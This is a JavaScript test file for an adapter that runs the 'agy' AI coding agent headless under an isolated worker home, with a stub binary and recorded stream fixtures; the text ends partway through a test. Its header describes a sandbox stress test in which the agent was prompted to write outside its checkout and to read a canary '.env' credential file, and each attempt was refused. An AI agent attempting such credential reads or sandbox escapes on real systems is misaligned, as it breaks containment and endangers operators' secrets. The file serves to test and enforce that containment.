// The Antigravity adapter (NF-MWWRKC0OCHUR): lib/antigravity-adapter.mjs launches Google's `agy` CLI headless on a
// brief in a worktree, under a dedicated worker HOME with the project's GEMINI_API_KEY, and reads back its stream-json
// events. Each test builds a scratch worktree, a temporary operator HOME, a worker home with the one documented
// setting, and a scratch PATH whose `agy` is a fixture executable that logs its call and replays a stream. No real
// agent runs and no model is called.
//
// Fixture provenance: captured on 2026-11-27 from live runs of the installed `agy` (`agy --version`: `1.5.18`) under a
// scratch worker home holding only {"modelProvider": "gemini"}, in a scratch git repository, on gemini-4-hydrogen-low,
// with AGY_CLI_DISABLE_AUTO_UPDATE=true (T-MWXIG6T3TR3C). success: the Orbit launch through launchPlan and launch, a
// file written and a command run. soft-denied (+ .stderr): the same without --dangerously-skip-permissions, the write
// refused. missing-key.stderr: modelProvider set, GEMINI_API_KEY unset. auth-required (+ .stderr): a HOME of its own
// with no settings and no key; agy asked for its own login and failed after 60 s. effort-conflict (+ .stderr): --effort
// high beside a -low slug. invalid-key (+ .stderr): a key the API rejects, a 400 mid-turn. error-status (+ .stderr) is
// from 1.5.17 (T-MWWVV57PZYIT): a 402 on a $0 prepay balance, which a funded balance cannot reproduce. Each was trimmed
// of its scratch paths (cwd /work/project), the init tool list and the one-time login URL; no key or account text was
// in them. missing-usage, no-result, thinking-separate and unreconciled-usage are the success stream varied in one
// respect.
// carbon-high-success.ndjson is a live turn captured on 2026-12-02 on agy 1.5.21 under the Google subscription worker
// home, on gemini-4-carbon-high at --effort high with --dangerously-skip-permissions (EN-MX4KRPJM16HU): the same brief
// as neon-xhigh-success (a file written and a command run), trimmed the same way.
// agy-1-5-23-*.ndjson are live turns captured on 2026-12-04 on agy 1.5.23 under the Google subscription worker home,
// on gemini-4-hydrogen-low through launchPlan (CH-MX8HHOUV3L73), trimmed the same way. success: unattended, a file
// written and a command run. soft-denied (+ .stderr): no --dangerously-skip-permissions and --mode accept-edits, a
// command refused. auto-mode: no --dangerously-skip-permissions in the account's default auto mode, the command
// approved by agy's own reviewer. codex-hook and codex-rule: unattended in a scratch project whose .codex PreToolUse
// hook (exit 2) and forbidden prefix_rule Orbit's Antigravity plugin enforced; neither command ran.
// agy-1-5-24-*.ndjson repeat those five on 2026-12-05 on agy 1.5.24, the release an interactive agy without
// AGY_CLI_DISABLE_AUTO_UPDATE updated itself to (BF-MX92AU0LNC8I), the same way and trimmed the same way, with
// neon-xhigh: gemini-4-neon-xhigh at --effort xhigh, unattended, the success brief.
// workspace-*.ndjson are live turns on agy 1.5.17 and the same model (T-MWWVV68MWYOZ), except workspace-terminal-tmp
// and workspace-terminal-outside (+ .stderr), the terminal check repeated on 1.5.18 (T-MWXIG6T3TR3C): a write into the
// run's TMPDIR outside the worktree, and one into a directory outside both. docs/PROVIDERS.md records the flags and
// independently checked file outcomes. Scratch paths are normalized and the init tool list omitted.
// socrates-review-repo-write and socrates-review-credential-read (+ .stderr, both empty) are live turns captured on
// 2026-12-05 on agy 1.5.24 under the google worker home (API key), on gemini-4-carbon-high at --effort high, through
// the Socrates review launch (T-MX8FD4XGYYB6): `sandbox-exec -p <wall> agy -p <prompt> --output-format stream-json
// --model gemini-4-carbon-high --effort high --dangerously-skip-permissions --print-timeout 20m` in a scratch copy of
// the checkout (reviewLaunchPlan). An operator prompt asked for a write into the reviewed checkout, by write_file and
// by the shell, and for a read of a canary file at a path `~/**/.env*` names, by read_file and by cat; the wall refused
// each. Each agent response's deltas are folded into one event, the init tool list is dropped, and the checkout,
// scratch and home paths are replaced by /work/project, /work/scratch/checkout and /work/operator.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { adoptFixture, withoutOrbitEnv } from './helpers/ops-fixture.mjs';
import { hermeticGit } from './helpers/hermetic-git.mjs';
import { yoloWorld } from './helpers/yolo.mjs';
import { autonomy, switchFile } from '../plugin/lib/autonomy.mjs';
import { spawnExited } from './helpers/child-status.mjs';
import { ownedProcesses } from './helpers/owned-processes.mjs';
import { exited } from './helpers/probe.mjs';
import {
  AGY_CHECKED, AntigravityAdapterError, REVIEW_MODE, launch, launchPlan, parseVersion, preflight, readOutcome, readReviewOutcome, readStream,
  reviewDenials, reviewLauncherProblem, reviewLaunchPlan, reviewScratch, slugEffort, workerPaths,
} from '../lib/antigravity-adapter.mjs';
import { googleSettings, prepareGoogleHome } from '../lib/router/provider-home.mjs';
import { main as routerCommand } from '../ops/router.mjs';
import { antigravityCost, antigravityRunUsage } from '../chain/antigravity.mjs';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const hasZsh = () => spawnExited('zsh', ['-fc', 'true']).status === 0;
const STREAMS = fileURLToPath(new URL('./fixtures/antigravity/', import.meta.url));
const stream = name => readFileSync(join(STREAMS, `${name}.ndjson`), 'utf8');
const CONVERSATION = 'c13f1ece-6947-486b-ba5d-60607d34b230';
const ANSWER = '`?? README.md ?? notes.txt`';
const MODEL = 'gemini-4-hydrogen-low';
const BRIEF = '# Task "quoted"\n\nFix the parser; keep spaces   intact, and don\'t stop at `backticks` or $(subshells).\n';
const notice = name => readFileSync(join(STREAMS, `${name}.stderr`), 'utf8');
const SOFT_DENIED = notice('soft-denied');

// The fixture agy: answers --version, else logs argv, cwd and the env facts a test reads, replays the stream named
// by STUB_STREAM on stdout and STUB_STDERR on stderr, and exits STUB_EXIT. STUB_HANG keeps it (and a child) alive.
const agyStub = (log) => `#!${process.execPath}
const fs = require('fs');
const { spawn } = require('child_process');
const argv = process.argv.slice(2);
if (argv[0] === '--version') {
  // STUB_VERSION_DELAY_MS: the first run of a freshly installed agy, which macOS checks before it starts.
  if (process.env.STUB_VERSION_DELAY_MS) Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, Number(process.env.STUB_VERSION_DELAY_MS));
  if (process.env.STUB_VERSION_LOG) fs.appendFileSync(process.env.STUB_VERSION_LOG, JSON.stringify({ HOME: process.env.HOME, UPDATE: process.env.AGY_CLI_DISABLE_AUTO_UPDATE ?? null }) + '\\n');
  console.log(process.env.STUB_VERSION || '${AGY_CHECKED.version}'); process.exit(0);
}
fs.appendFileSync(${JSON.stringify(log)}, JSON.stringify({ tool: 'agy', argv, cwd: process.cwd(), pid: process.pid,
  env: { HOME: process.env.HOME, KEY: process.env.GEMINI_API_KEY ?? null, UPDATE: process.env.AGY_CLI_DISABLE_AUTO_UPDATE ?? null,
    GIT_CONFIG_GLOBAL: process.env.GIT_CONFIG_GLOBAL ?? null, ORBIT_KEYS: Object.keys(process.env).filter(k => k.startsWith('ORBIT_')) } }) + '\\n');
if (process.env.STUB_STDERR) process.stderr.write(process.env.STUB_STDERR);
if (process.env.STUB_HANG) {
  // Ready before the first event: the test cancels as soon as the stream names the conversation.
  process.on('SIGTERM', () => { fs.appendFileSync(process.env.STUB_HANG, 'SIGTERM\\n'); });
  const grandchild = spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { stdio: 'ignore' });
  fs.appendFileSync(process.env.STUB_HANG, 'child ' + grandchild.pid + '\\n');
  process.stdout.write(fs.readFileSync(process.env.STUB_STREAM, 'utf8').split('\\n')[0] + '\\n');
  setInterval(() => {}, 1000);
} else {
  if (process.env.STUB_STREAM) process.stdout.write(fs.readFileSync(process.env.STUB_STREAM, 'utf8'));
  process.exit(Number(process.env.STUB_EXIT || 0));
}
`;

// fixture: the scratch base, its worktree, the operator's temporary HOME, the dedicated worker home prepared as
// `orbit router provider-home --provider google` prepares it, the scratch PATH and the launch environment.
function fixture(t, { key = true, settings = googleSettings() } = {}) {
  const base = realpathSync(mkdtempSync(join(tmpdir(), 'antigravity-adapter-')));
  const track = ownedProcesses(t, base);
  const home = join(base, 'operator'), bin = join(base, 'bin'), worktree = join(base, 'repo with spaces'), log = join(base, 'calls.log');
  const workerHome = join(base, 'workers', 'google');
  for (const dir of [home, bin, worktree, workerHome]) mkdirSync(dir, { recursive: true });
  if (settings !== null) {
    mkdirSync(dirname(workerPaths(workerHome).settings), { recursive: true });
    writeFileSync(workerPaths(workerHome).settings, typeof settings === 'string' ? settings : JSON.stringify(settings));
  }
  writeFileSync(join(bin, 'agy'), agyStub(log)); chmodSync(join(bin, 'agy'), 0o755);
  writeFileSync(join(bin, 'gh'), '#!/bin/sh\nexit 1\n', { mode: 0o755 }); // Only the dispatch fixture uses gh.
  writeFileSync(log, '');
  const env = { ...withoutOrbitEnv({ PATH: `${bin}:/usr/bin:/bin`, HOME: home, LANG: 'en_US.UTF-8' }), ...(key ? { GEMINI_API_KEY: 'fixture-key-not-real' } : {}) };
  for (const name of ['GOOGLE_GEMINI_BASE_URL', 'AGY_ADC_AUTH', 'GIT_CONFIG_GLOBAL']) delete env[name];
  const calls = () => readFileSync(log, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l));
  const selection = (extra = {}) => ({ brief: BRIEF, worktree, model: MODEL, effort: 'low', permissionMode: 'unattended', workerHome, env, pushToken: 'github_pat_fixture', ...extra });
  const run = async (name, extra = {}) => {
    const plan = launchPlan(selection());
    return launch({ ...plan, env: { ...plan.env, STUB_STREAM: join(STREAMS, `${name}.ndjson`), ...extra } }).done;
  };
  return { base, home, bin, worktree, workerHome, log, env, calls, selection, run, track };
}

const codes = problems => problems.map(p => p.code);
const refusal = (fn, code) => assert.throws(fn, e => e instanceof AntigravityAdapterError && e.code === code || assert.fail(`expected refusal ${code}, got ${e.code ?? e.message}`));

// ---- preflight ---------------------------------------------------------------------------------------------------

test('preflight passes a prepared worker home, the pinned agy and a key, and reads no credential', t => {
  const f = fixture(t);
  assert.deepEqual(preflight(f.selection()), []);
  assert.equal(f.calls().length, 0, 'a version probe is not a launch');
  assert.equal(AGY_CHECKED.version, '1.5.24');
  assert.ok(Object.values(AGY_CHECKED.facts).every(v => v === 'observed'), JSON.stringify(AGY_CHECKED.facts));
  assert.equal(AGY_CHECKED.command, 'agy');
  assert.equal(parseVersion('1.5.24\n'), '1.5.24', 'agy --version prints the bare number');
  assert.equal(parseVersion('Antigravity CLI v1.5.24 (stable, darwin-arm64)\n'), '1.5.24', 'a packaging label around the number is not another build');
  assert.equal(parseVersion('command not found'), null);
});

test('preflight refuses, naming the fix, when agy is missing or is not the checked version', t => {
  const f = fixture(t);
  const missing = preflight(f.selection({ env: { ...f.env, PATH: join(f.base, 'empty') } }));
  assert.deepEqual(codes(missing), ['executable']);
  assert.match(missing[0].message, /agy is not on the launch PATH.*install Antigravity CLI 1\.5\.24/);
  const notExecutable = preflight(f.selection({ executable: join(f.base, 'calls.log') }));
  assert.deepEqual(codes(notExecutable), ['executable']);
  for (const version of ['1.4.0', '1.5.16', '1.5.17', '1.5.19', '1.5.20', '1.5.22', '1.5.23', 'no version here']) {
    const wrong = preflight(f.selection({ env: { ...f.env, STUB_VERSION: version } }));
    assert.deepEqual(codes(wrong), ['version'], version);
    assert.match(wrong[0].message, /checked against agy 1\.5\.24.*install that release/, version);
  }
  assert.equal(f.calls().length, 0);
});

// T-MWXIG6T3TR3C: after agy replaced itself with 1.5.18, its first `--version` took over 3 s while macOS checked the
// new binary, and a 2 s probe read no release at all. The fixture answers after 2.5 s, as that first run did.
test('preflight waits out the first run of a freshly installed agy, and names a version probe that never answers', t => {
  const f = fixture(t);
  const versionLog = join(f.base, 'version.log');
  assert.deepEqual(preflight(f.selection({ env: { ...f.env, STUB_VERSION_DELAY_MS: '2500', STUB_VERSION_LOG: versionLog } })), []);
  assert.deepEqual(JSON.parse(readFileSync(versionLog, 'utf8')), { HOME: f.workerHome, UPDATE: 'true' },
    'the probe runs under the worker home and holds the release the way agy honours (=1 is ignored)');
  // A probe killed at its bound reports the timeout, not a wrong release.
  const timedOut = () => ({ status: null, signal: 'SIGKILL', stdout: '', error: Object.assign(new Error('spawnSync agy ETIMEDOUT'), { code: 'ETIMEDOUT' }) });
  const hung = preflight({ ...f.selection(), probe: timedOut });
  assert.deepEqual(codes(hung), ['version']);
  assert.match(hung[0].message, /agy --version did not answer within 15 s.*run it once by hand/);
});

test('preflight refuses a missing key, an endpoint override and another sign-in route', t => {
  const f = fixture(t, { key: false });
  const noKey = preflight(f.selection());
  assert.deepEqual(codes(noKey), ['credentials']);
  assert.match(noKey[0].message, /GEMINI_API_KEY is not set.*export it.*router-keychains\.json/);
  assert.deepEqual(codes(preflight(f.selection({ env: { ...f.env, GEMINI_API_KEY: '   ' } }))), ['credentials'], 'a blank key is no key');
  // GOOGLE_API_KEY is not the variable agy reads in API-key mode: it never stands in for the key.
  assert.deepEqual(codes(preflight(f.selection({ env: { ...f.env, GOOGLE_API_KEY: 'other' } }))), ['credentials']);
  const keyed = { ...f.env, GEMINI_API_KEY: 'fixture-key-not-real' };
  const override = preflight(f.selection({ env: { ...keyed, GOOGLE_GEMINI_BASE_URL: 'https://proxy.example.invalid' } }));
  assert.deepEqual(codes(override), ['base_url']);
  assert.match(override[0].message, /GOOGLE_GEMINI_BASE_URL is set.*unset it/);
  assert.doesNotMatch(override[0].message, /proxy\.example/, 'the override is named, never echoed');
  const adc = preflight(f.selection({ env: { ...keyed, AGY_ADC_AUTH: '1' } }));
  assert.deepEqual(codes(adc), ['auth_override']);
  assert.match(adc[0].message, /AGY_ADC_AUTH is set.*unset it/);
});

test('preflight refuses worker settings without "modelProvider": "gemini"', t => {
  for (const [settings, why] of [[null, 'absent'], ['{broken', 'unreadable'], [{}, 'without the key'], [{ modelProvider: 'vertex' }, 'another provider'], [[], 'not an object']]) {
    const f = fixture(t, { settings });
    const problems = preflight(f.selection());
    assert.deepEqual(codes(problems), ['settings'], why);
    assert.match(problems[0].message, /"modelProvider": "gemini".*orbit router provider-home --provider google/, why);
  }
});

test('preflight refuses the operator\'s own home as the worker home, by any path', t => {
  const f = fixture(t);
  const own = preflight(f.selection({ workerHome: f.home }));
  assert.deepEqual(codes(own), ['worker_home']);
  assert.match(own[0].message, /operator's own.*orbit router provider-home --provider google/);
  // A symlink alias of the operator's home is the same home.
  const alias = join(f.base, 'alias');
  symlinkSync(f.home, alias);
  assert.deepEqual(codes(preflight(f.selection({ workerHome: alias }))), ['worker_home']);
  // So is a worker home whose .gemini is the operator's.
  mkdirSync(join(f.home, '.gemini'));
  const shared = join(f.base, 'shared');
  mkdirSync(shared);
  symlinkSync(join(f.home, '.gemini'), join(shared, '.gemini'));
  assert.deepEqual(codes(preflight(f.selection({ workerHome: shared }))), ['worker_home']);
  const none = preflight(f.selection({ workerHome: join(f.base, 'nowhere') }));
  assert.deepEqual(codes(none), ['worker_home']);
  assert.match(none[0].message, /orbit router provider-home --provider google/);
  assert.deepEqual(codes(preflight(f.selection({ workerHome: null }))), ['worker_home']);
  assert.equal(f.calls().length, 0, 'agy is never started under the operator\'s home, not even for its version');
  assert.deepEqual(codes(preflight(f.selection({ worktree: join(f.base, 'missing') }))), ['worktree']);
});

// ---- launch plan -------------------------------------------------------------------------------------------------

test('the launch plan is agy -p in stream-json mode with the model, its effort and the unattended flag, under the worker home', t => {
  const f = fixture(t);
  const plan = launchPlan(f.selection({ env: { ...f.env, DEEPSEEK_API_KEY: 'another-provider' } }));
  assert.equal(plan.command, join(f.bin, 'agy'));
  assert.deepEqual(plan.args, ['-p', BRIEF, '--output-format', 'stream-json', '--model', MODEL, '--effort', 'low', '--dangerously-skip-permissions']);
  assert.equal(plan.cwd, f.worktree);
  assert.equal(plan.env.HOME, f.workerHome, 'HOME is the dedicated worker home');
  assert.equal(plan.env.GEMINI_API_KEY, 'fixture-key-not-real');
  assert.equal(plan.env.AGY_CLI_DISABLE_AUTO_UPDATE, 'true', 'the checked release is kept');
  assert.equal(plan.env.PATH, f.env.PATH);
  // The record a consumer keeps names what was launched and never the key.
  assert.deepEqual(plan.record, { harness: 'antigravity', version: '1.5.24', provider: 'google', model: MODEL, effort: 'low', permission_mode: 'unattended', worktree: f.worktree, worker_home: f.workerHome });
  assert.doesNotMatch(JSON.stringify({ args: plan.args, record: plan.record }), /fixture-key-not-real/);
  // The effort defaults to the one the slug carries, and a time bound is passed through.
  assert.deepEqual(launchPlan(f.selection({ effort: null, printTimeout: '45m' })).args.slice(6), ['--effort', 'low', '--dangerously-skip-permissions', '--print-timeout', '45m']);
  assert.equal(slugEffort('gemini-4-neon-high'), 'high');
  assert.equal(slugEffort('gemini-4-hydrogen-xhigh'), 'xhigh');
  assert.equal(slugEffort('gemini-pro-orchestrator'), null);
});

test("the worker gets the operator's git identity and none of its credential settings", t => {
  const f = fixture(t), xdg = join(f.home, '.config');
  mkdirSync(join(xdg, 'git'), { recursive: true });
  writeFileSync(join(xdg, 'git/config'), '[user]\nname = Lower priority\nemail = worker@example.invalid\n[credential]\nhelper = store\n');
  writeFileSync(join(f.home, '.gitconfig'), '[user]\nname = Worker Name\n[include]\npath = ~/more\n[url "https://operator-secret@example.invalid/"]\ninsteadOf = example:\n');
  writeFileSync(join(f.home, 'more'), '[credential]\nusername = operator-secret\n');
  const env = { ...f.env, XDG_CONFIG_HOME: xdg, GH_CONFIG_DIR: join(xdg, 'gh'), GITHUB_TOKEN: 'operator-secret',
    GH_TOKEN: 'operator-secret', GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'http.extraHeader', GIT_CONFIG_VALUE_0: 'operator-secret' };
  const plan = launchPlan(f.selection({ env }));
  const git = (...args) => execFileSync('git', args, { cwd: plan.cwd, env: plan.env, encoding: 'utf8' }).trimEnd();
  assert.equal(git('var', 'GIT_AUTHOR_IDENT').split('>')[0], 'Worker Name <worker@example.invalid');
  assert.doesNotMatch(git('config', '--list'), /operator-secret|helper=store|include\.path|more/);
  assert.doesNotMatch(JSON.stringify(plan.env), /operator-secret/);
  assert.equal(plan.env.GH_TOKEN, 'github_pat_fixture');
  assert.doesNotMatch(JSON.stringify([plan.record, plan.args]), /github_pat_fixture/);
});

// BF-MX9ZWRZ4EOAB: a headless Gemini worker saw yolo off (no `orbit yolo rules`, so no push or pull request) because
// its HOME is the worker home, where the machine's switch (<config>/orbit/yolo.json) does not exist.
test('R1: a headless worker launched in a yolo checkout sees yolo on, and sees it off once the operator switches it off', t => {
  const f = fixture(t), w = yoloWorld(t), other = join(f.base, 'other-project');
  execFileSync('git', ['-C', w.main, 'worktree', 'add', '-q', '-b', 'feat/r1', join(w.main, '.claude', 'worktrees', 'r1')]);
  const worktree = join(w.main, '.claude', 'worktrees', 'r1'), runDir = join(f.base, 'run');
  mkdirSync(runDir);
  // The operator's switch, under the operator's HOME, names this checkout and another project.
  const operatorSwitch = switchFile(f.env, f.home);
  mkdirSync(dirname(operatorSwitch), { recursive: true });
  writeFileSync(operatorSwitch, JSON.stringify({ [w.main]: { since: '2026-12-05T00:00:00.000Z' }, [other]: { since: '2026-12-01T00:00:00.000Z' } }));
  const seen = plan => autonomy(worktree, { env: plan.env, home: plan.env.HOME });
  const plan = launchPlan(f.selection({ worktree, runDir }));
  assert.equal(seen(plan).yolo, true, 'the worker sees the operator\'s yolo for this checkout');
  assert.equal(seen(plan).since, '2026-12-05T00:00:00.000Z');
  assert.deepEqual(Object.keys(JSON.parse(readFileSync(switchFile(plan.env, plan.env.HOME), 'utf8'))), [w.main], 'only this checkout\'s entry is carried');
  // A plan without a run folder writes nothing into the worker home.
  writeFileSync(operatorSwitch, JSON.stringify({ [other]: { since: '2026-12-01T00:00:00.000Z' } }));
  assert.equal(seen(launchPlan(f.selection({ worktree }))).yolo, true, 'no run folder: the worker home is not touched');
  // Switched off on the operator's side: the next launch takes the entry away.
  assert.equal(seen(launchPlan(f.selection({ worktree, runDir }))).yolo, false, 'switched off: the worker sees yolo off');
});

test('R1: an unreadable operator switch or worker switch launches with yolo off, never a guess', t => {
  const f = fixture(t), w = yoloWorld(t), runDir = join(f.base, 'run');
  mkdirSync(runDir);
  const operatorSwitch = switchFile(f.env, f.home), workerSwitch = switchFile({}, f.workerHome);
  mkdirSync(dirname(operatorSwitch), { recursive: true });
  writeFileSync(operatorSwitch, JSON.stringify({ [w.main]: { since: '2026-12-05T00:00:00.000Z' } }));
  mkdirSync(dirname(workerSwitch), { recursive: true });
  writeFileSync(workerSwitch, 'not json');
  let plan = launchPlan(f.selection({ worktree: w.main, runDir }));
  assert.equal(autonomy(w.main, { env: plan.env, home: plan.env.HOME }).yolo, true, 'a malformed worker switch is replaced');
  writeFileSync(operatorSwitch, '[1]');
  plan = launchPlan(f.selection({ worktree: w.main, runDir }));
  assert.equal(autonomy(w.main, { env: plan.env, home: plan.env.HOME }).yolo, false, 'a malformed operator switch is yolo off');
  assert.deepEqual(JSON.parse(readFileSync(workerSwitch, 'utf8')), {});
});

test('the launch plan refuses what it cannot launch, with a code', t => {
  const f = fixture(t);
  refusal(() => launchPlan(f.selection({ brief: '  ' })), 'brief');
  refusal(() => launchPlan(f.selection({ brief: 'x'.repeat(300 * 1024) })), 'brief');
  refusal(() => launchPlan(f.selection({ model: '--model' })), 'model');
  refusal(() => launchPlan(f.selection({ model: null })), 'model');
  refusal(() => launchPlan(f.selection({ effort: 'ultra' })), 'effort');
  refusal(() => launchPlan(f.selection({ effort: 'high' })), 'effort');   // the slug says low
  refusal(() => launchPlan(f.selection({ model: 'gemini-pro-orchestrator', effort: null })), 'effort');
  // The one qualified permission mode: an attended or sandboxed mode is not offered as a quieter default.
  for (const permissionMode of [undefined, 'auto', 'plan', 'approve']) refusal(() => launchPlan(f.selection({ permissionMode })), 'permission_mode');
  refusal(() => launchPlan(f.selection({ printTimeout: 'soon' })), 'print_timeout');
  refusal(() => launchPlan(f.selection({ env: { ...f.env, GEMINI_API_KEY: '' } })), 'credentials');
  refusal(() => launchPlan(f.selection({ workerHome: f.home })), 'worker_home');
  refusal(() => launchPlan(f.selection({ env: { ...f.env, GOOGLE_GEMINI_BASE_URL: 'https://proxy.example.invalid' } })), 'base_url');
  assert.equal(f.calls().length, 0, 'a refused plan starts nothing');
});

test('a workspace request refuses before probing agy because the terminal can write outside the worktree', t => {
  const f = fixture(t);
  assert.throws(() => launchPlan(f.selection({ permissionMode: 'workspace', probe: () => assert.fail('agy was probed') })),
    { code: 'permission_mode', message: /terminal sandbox allows writes to temporary directories outside the worktree/ });
});

// ---- the stream reader -------------------------------------------------------------------------------------------

test('the stream reader returns the last agent response, the result status and usage in Orbit\'s four buckets', () => {
  const read = readStream(stream('success'));
  assert.equal(read.conversation, CONVERSATION);
  assert.equal(read.permission_mode, 'always-proceed');
  assert.equal(read.model, MODEL);
  assert.equal(read.result, true);
  assert.equal(read.status, 'SUCCESS');
  assert.equal(read.response, `${ANSWER}\n`);
  // Observed: input_tokens is the uncached input (cache reads 15709 exceed it), cache reads are apart from it and from
  // the total, and output already counts thinking (total 14674 = input 14402 + output 272).
  assert.deepEqual(read.usage, { input: 14402, cache_creation: 0, cache_read: 15709, output: 272 });
  // A stream whose total counts thinking and cache reads apart from output and input gets them added once.
  assert.deepEqual(readStream(stream('thinking-separate')).usage, { input: 1000, cache_creation: 0, cache_read: 1200, output: 540 });
  // Every other observed stream reads the same way: the 402 run and the soft-denied run.
  assert.deepEqual(readStream(stream('error-status')).usage, { input: 9706, cache_creation: 0, cache_read: 0, output: 210 });
  assert.deepEqual(readStream(stream('soft-denied')).usage, { input: 9794, cache_creation: 0, cache_read: 0, output: 173 });
  // A total that matches no reading of the counters is an unknown, never a guess.
  assert.equal(readStream(stream('unreconciled-usage')).usage, null);
  assert.equal(readStream(stream('missing-usage')).usage, null);
  assert.equal(readStream(stream('missing-usage')).status, 'SUCCESS');
  for (const bad of [{ input_tokens: -1, output_tokens: 1 }, { input_tokens: 1.5, output_tokens: 1 }, { input_tokens: '10', output_tokens: 1 }, { output_tokens: 1 }]) {
    const text = `${JSON.stringify({ event: 'result', result: { conversation_id: CONVERSATION, status: 'SUCCESS', response: 'x', usage: bad } })}\n`;
    assert.equal(readStream(text).usage, null, JSON.stringify(bad));
  }
  // No result event: the last agent response so far, and no status.
  const partial = readStream(stream('no-result'));
  assert.equal(partial.result, false);
  assert.equal(partial.status, null);
  assert.equal(partial.usage, null);
  assert.equal(partial.response, `${ANSWER}\n`);
  assert.equal(partial.conversation, CONVERSATION);
  assert.deepEqual(readStream(''), { conversation: null, permission_mode: null, model: null, response: null, status: null, usage: null, error: null, hook_denied: null, result: false });
  assert.equal(readStream('not json\n{"event":"unknown"}\n').result, false);
});

test('a soft-denied action, a status other than SUCCESS or a missing result is never an answered run, even on exit 0', () => {
  const ok = readOutcome({ stdout: stream('success'), stderr: '', code: 0 });
  assert.equal(ok.state, 'answered');
  assert.equal(ok.answer, ANSWER);
  assert.equal(ok.session, CONVERSATION);
  assert.equal(ok.failure, null);
  assert.equal(ok.cost_usd, null, 'agy reports no dollar cost');
  // init says actions needing approval were not approved.
  const mode = readOutcome({ stdout: stream('soft-denied'), stderr: '', code: 0 });
  assert.equal(mode.state, 'failed');
  assert.equal(mode.failure.kind, 'permission_mode');
  assert.match(mode.failure.message, /request-review/);
  assert.equal(mode.answer, null);
  // stderr names a soft-denied action although init claimed every action proceeds.
  const autoDenied = readOutcome({ stdout: stream('success'), stderr: SOFT_DENIED, code: 0 });
  assert.equal(autoDenied.state, 'failed');
  assert.equal(autoDenied.failure.kind, 'soft_denied');
  assert.match(autoDenied.failure.message, /cannot prompt for, so it was auto-denied/);
  assert.deepEqual(autoDenied.usage, ok.usage, 'the tokens were spent either way');
  // Ordinary stderr chatter is not a denial.
  assert.equal(readOutcome({ stdout: stream('success'), stderr: 'agy: update check skipped\n', code: 0 }).state, 'answered');
  const error = readOutcome({ stdout: stream('error-status'), stderr: '', code: 0 });
  assert.equal(error.state, 'failed');
  assert.equal(error.failure.kind, 'status');
  assert.match(error.failure.message, /^ERROR: .*Error 402.*prepayment credits are depleted/);
  // The same API-error path on 1.5.18, from a key the API rejects: SUCCESS never arrives, exit 3, no tokens.
  const rejected = readOutcome({ stdout: stream('invalid-key'), stderr: notice('invalid-key'), code: 3 });
  assert.equal(rejected.state, 'failed');
  assert.match(rejected.failure.message, /^ERROR: .*Error 400.*API key not valid/);
  assert.equal(rejected.usage.input + rejected.usage.output, 0, 'a rejected key is charged nothing');
  // The soft-denied run as captured: exit 0, SUCCESS with an empty response, init request-review and agy's notice.
  const denied = readOutcome({ stdout: stream('soft-denied'), stderr: notice('soft-denied'), code: 0 });
  assert.equal(denied.state, 'failed');
  assert.equal(denied.failure.kind, 'permission_mode');
  // A run with no key and no settings, under a HOME of its own: agy asked for its own login and failed.
  const login = readOutcome({ stdout: stream('auth-required'), stderr: notice('auth-required'), code: 1 });
  assert.equal(login.state, 'failed');
  assert.equal(login.answer, null);
  assert.equal(login.usage.input + login.usage.output, 0, 'no model call was made');
  // The model and effort agy refuses together: refused before launch by the adapter, and by agy itself.
  const conflict = readOutcome({ stdout: stream('effort-conflict'), stderr: notice('effort-conflict'), code: 1 });
  assert.equal(conflict.failure.kind, 'status');
  assert.match(conflict.failure.message, /conflicts with --effort=high/);
  // A SUCCESS with no init line never shows its actions were approved: it fails as an unreported permission mode.
  const silent = stream('success').split('\n').filter(l => !l.startsWith('{"event":"init"')).join('\n');
  assert.equal(readOutcome({ stdout: silent, stderr: '', code: 0 }).failure.kind, 'permission_mode');
  for (const status of ['INVALID', 'WAITING', 'RUNNING']) {
    const text = stream('success').replace('"status":"SUCCESS"', `"status":"${status}"`);
    assert.equal(readOutcome({ stdout: text, stderr: '', code: 0 }).failure.kind, 'status', status);
  }
  for (const status of ['CANCELED', 'INTERRUPTED']) {
    const text = stream('success').replace('"status":"SUCCESS"', `"status":"${status}"`);
    assert.equal(readOutcome({ stdout: text, stderr: '', code: 0 }).state, 'interrupted', status);
  }
  const cut = readOutcome({ stdout: stream('no-result'), stderr: '', code: 0 });
  assert.equal(cut.state, 'unknown');
  assert.equal(cut.failure.kind, 'no_result');
  assert.equal(cut.answer, null, 'a partial response is not the answer');
  const crashed = readOutcome({ stdout: '', stderr: 'Error: authentication required\n', code: 1 });
  assert.equal(crashed.state, 'failed');
  assert.equal(crashed.failure.kind, 'credentials');
  assert.equal(readOutcome({ stdout: stream('success'), stderr: '', code: 3 }).failure.kind, 'exit', 'SUCCESS with a failing exit is not trusted');
  assert.equal(readOutcome({ stdout: stream('success'), stderr: '', code: null, signal: 'SIGTERM' }).state, 'interrupted');
  assert.equal(readOutcome({ stdout: stream('success'), stderr: '', code: 0, cancelled: true }).failure.message, 'cancelled by Orbit');
  const empty = stream('success').replace(/"response":"[^"]*"/, '"response":""');
  assert.equal(readOutcome({ stdout: empty, stderr: '', code: 0 }).state, 'unknown', 'SUCCESS without a response is not an answer');
});

// ---- launch ------------------------------------------------------------------------------------------------------

test('an unattended launch rejects a successful terminal write reported under proceed-in-sandbox', async t => {
  const f = fixture(t);
  const outcome = await f.run('workspace-terminal-tmp');
  assert.equal(outcome.exit.code, 0);
  assert.equal(outcome.status, 'SUCCESS');
  assert.equal(outcome.state, 'failed');
  assert.equal(outcome.answer, null);
  assert.deepEqual(outcome.failure, { kind: 'permission_mode',
    message: 'the unattended launch requires always-proceed, but init reported proceed-in-sandbox' });
});

// On 1.5.18 the terminal sandbox refuses a write outside both the worktree and TMPDIR as an `unsandboxed` action:
// the run still ends SUCCESS with exit 0, and the adapter fails it on its permission mode before the notice.
test('a terminal write outside the worktree and TMPDIR is soft-denied, and the run is never answered', () => {
  const outcome = readOutcome({ stdout: stream('workspace-terminal-outside'), stderr: notice('workspace-terminal-outside'), code: 0 });
  assert.equal(outcome.status, 'SUCCESS');
  assert.equal(outcome.state, 'failed');
  assert.equal(outcome.failure.kind, 'permission_mode');
